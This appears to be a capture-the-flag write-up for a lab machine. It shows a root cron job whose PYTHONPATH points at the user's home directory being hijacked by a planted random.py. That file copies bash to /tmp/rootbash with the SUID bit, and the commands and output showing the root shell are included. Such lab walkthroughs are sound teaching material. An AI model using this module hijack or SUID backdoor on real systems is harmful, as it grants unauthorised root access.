* **Difficulty**: Medium
* **Categories**: Python
* **Description**: The user can hijack a python script via a misconfigured cron job.
* **Author**: malwaredetective

After logging into the host, we discover a python script that's owned by root user within our home directory. 

```
hacker@root-crawler-level-12:~$ ls -la cybersecurityfacts.py
-rw-r--r-- 1 root root 495 Jun 16 19:10 cybersecurityfacts.py
```

Reviewing the script, it appears to select a random cyber security fact and broadcast the message using the `wall` command. 

```python
import random
import os
facts = [
    '1. Disable unused services to reduce your attack surface.',
    '2. Use strong, unique passwords and enable 2FA where possible.',
    '3. Keep your system and all packages up-to-date with security patches.',
    '4. Regularly review user accounts and remove unneeded ones.',
    '5. Use the principle of least privilege: only give users the access they need.'
]
fact = random.choice(facts)
os.system(f'echo \"[Cybersecurity Tip] {fact}\" | wall')
```

While attempting to solve this box, you might be interrupted by the output of that script. 

```
Broadcast message from root@root-crawler-level-12 (somewhere) (Mon Aug 18 00:39

[Cybersecurity Tip] 5. Use the principle of least privilege: only give users the access they need.
```

Enumerating for cron jobs, we discover that the script is being executed by the root user once a minute. 

```
hacker@root-crawler-level-12:~$ cat /etc/crontab
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
# You can also override PATH, but by default, newer versions inherit it from the environment
#PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name command to be executed
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
#
* * * * * root PYTHONPATH=/home/hacker python3 /home/hacker/cybersecurityfacts.py
```

Although we don't have permission to modify the contents of the script, the cron job does contain a misconfiguration that can be exploited: `* * * * * root PYTHONPATH=/home/hacker python3 /home/hacker/cybersecurityfacts.py`. The script is setting the `PYTHONPATH` variable to our users home directory. Because of this, we can attempt to hijack a Python library that's imported by the script. 

To perform this attack, I created a Python script: `/home/hacker/random.py` with a simple payload that will attempt to create a bash SUID binary. 

```python
#!/usr/bin/env python3
import os

os.system("cp /bin/bash /tmp/rootbash")
os.system("chmod +s /tmp/rootbash")
```

After creating the payload, we can run `/opt/tools/pspy64` to monitor processes executing in the background and confirm whether or not our payload was successful. 

```
hacker@root-crawler-level-12:/opt/tools$ ./pspy64
pspy - version: v1.2.1 - Commit SHA: f9e6a1590a4312b9faa093d8dc84e19567977a6d


     ██▓███    ██████  ██▓███ ▓██   ██▓
    ▓██░  ██▒▒██    ▒ ▓██░  ██▒▒██  ██▒
    ▓██░ ██▓▒░ ▓██▄   ▓██░ ██▓▒ ▒██ ██░
    ▒██▄█▓▒ ▒  ▒   ██▒▒██▄█▓▒ ▒ ░ ▐██▓░
    ▒██▒ ░  ░▒██████▒▒▒██▒ ░  ░ ░ ██▒▓░
    ▒▓▒░ ░  ░▒ ▒▓▒ ▒ ░▒▓▒░ ░  ░  ██▒▒▒
    ░▒ ░     ░ ░▒  ░ ░░▒ ░     ▓██ ░▒░
    ░░       ░  ░  ░  ░░       ▒ ▒ ░░
                   ░           ░ ░
                               ░ ░

Config: Printing events (colored=true): processes=true | file-system-events=false ||| Scanning for processes every 100ms and on inotify events ||| Watching directories: [/usr /tmp /etc /home /var /opt] (recursive) | [] (non-recursive)
Draining file system events due to startup...
done
2025/08/18 00:46:46 CMD: UID=1001  PID=107    | ./pspy64
2025/08/18 00:46:46 CMD: UID=1001  PID=36     | -bash
2025/08/18 00:46:46 CMD: UID=1001  PID=35     | sshd: hacker@pts/1
2025/08/18 00:46:46 CMD: UID=0     PID=24     | sshd: hacker [priv]
2025/08/18 00:46:46 CMD: UID=0     PID=15     | /usr/sbin/cron -P
2025/08/18 00:46:46 CMD: UID=0     PID=7      | sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups
2025/08/18 00:46:46 CMD: UID=0     PID=1      | /bin/sh -c bash -c "service cron start; /usr/sbin/sshd -D"
2025/08/18 00:47:01 CMD: UID=0     PID=116    | /usr/sbin/CRON -P
2025/08/18 00:47:01 CMD: UID=0     PID=117    | /usr/sbin/CRON -P
2025/08/18 00:47:01 CMD: UID=0     PID=118    | python3 /home/hacker/cybersecurityfacts.py
2025/08/18 00:47:01 CMD: UID=0     PID=119    | python3 /home/hacker/cybersecurityfacts.py
2025/08/18 00:47:01 CMD: UID=0     PID=120    | cp /bin/bash /tmp/rootbash
2025/08/18 00:47:01 CMD: UID=0     PID=121    | sh -c -- chmod +s /tmp/rootbash
2025/08/18 00:47:01 CMD: UID=0     PID=122    | chmod +s /tmp/rootbash
```

As expected, we were able to successfully hijack the script and execute our payload.

```
hacker@root-crawler-level-12:/tmp$ ls -l rootbash
-rwsr-sr-x 1 root root 1446024 Aug 18 00:54 rootbash
```

As outlined within https://gtfobins.github.io/gtfobins/bash/#suid, we can escalate our privileges to root by executing our SUID bash binary and appending the `-p` flag.

```
hacker@root-crawler-level-12:/tmp$ ./rootbash -p
rootbash-5.2# id
uid=1001(hacker) gid=1001(hacker) euid=0(root) egid=0(root) groups=0(root),1001(hacker)
```

